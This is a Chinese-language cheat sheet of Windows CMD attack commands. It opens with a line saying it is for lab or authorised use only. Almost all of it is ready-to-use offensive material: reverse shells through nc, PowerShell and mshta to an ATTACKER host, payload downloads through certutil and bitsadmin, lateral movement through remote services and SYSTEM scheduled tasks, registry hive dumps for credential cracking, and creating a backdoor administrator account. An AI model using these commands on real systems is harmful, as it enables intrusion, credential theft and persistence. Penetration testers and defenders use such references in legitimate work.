# Windows CMD 攻擊指令速查

> 僅供本 lab 或明確授權的環境使用。

## 反向 shell

CMD 本身不支援 socket，通常靠外部程式：

```cmd
REM 用 nc
nc.exe -e cmd.exe ATTACKER 4444

REM 用 PowerShell 從 cmd 啟動
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};$w=New-Object IO.StreamWriter($s);while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object IO.StreamReader($b,0,$i)).ReadToEnd();$r=(iex $d 2>&1|Out-String);$w.Write($r+'PS> ');$w.Flush()}"

REM 用 mshta
mshta http://ATTACKER:8000/payload.hta

REM 用 certutil 下載再執行
certutil -urlcache -split -f http://ATTACKER:8000/nc.exe C:\Temp\nc.exe
```

## 下載檔案

```cmd
certutil -urlcache -split -f http://ATTACKER:8000/tool.exe C:\Temp\tool.exe
bitsadmin /transfer j /download /priority normal http://ATTACKER:8000/x.exe C:\Temp\x.exe
powershell -c "Invoke-WebRequest http://ATTACKER:8000/x -OutFile C:\Temp\x"
```

## 系統列舉

```cmd
whoami /all
net user
net localgroup administrators
net group "Domain Admins" /domain
systeminfo
ipconfig /all
netstat -ano
tasklist /v
wmic qfe list brief
wmic os get caption,version
dir /s /b C:\Users\*.txt
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
```

## 網路 / SMB

```cmd
net use \\HOST\C$ /user:DOMAIN\user pass
dir \\HOST\C$
smbclient.exe \\HOST\share      REM 若有
psexec.exe \\HOST -u user -p pass cmd.exe
wmic /node:HOST process call create "cmd.exe /c whoami"
```

## 服務 / 排程（橫向移動）

```cmd
sc \\HOST create svc1 binPath= "cmd /c C:\Temp\payload.exe"
sc \\HOST start svc1
schtasks /create /s HOST /tn t1 /tr C:\Temp\payload.exe /sc once /st 00:00 /ru SYSTEM
schtasks /run /s HOST /tn t1
```

## 憑證

```cmd
reg save HKLM\SAM sam.hive
reg save HKLM\SYSTEM system.hive
reg save HKLM\SECURITY security.hive
# 之後離線用 secretsdump.py / mimikatz 解析
```

## 帳號與提權

```cmd
net user hacker P@ssw0rd /add
net localgroup administrators hacker /add
# AlwaysInstallElevated 檢查
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
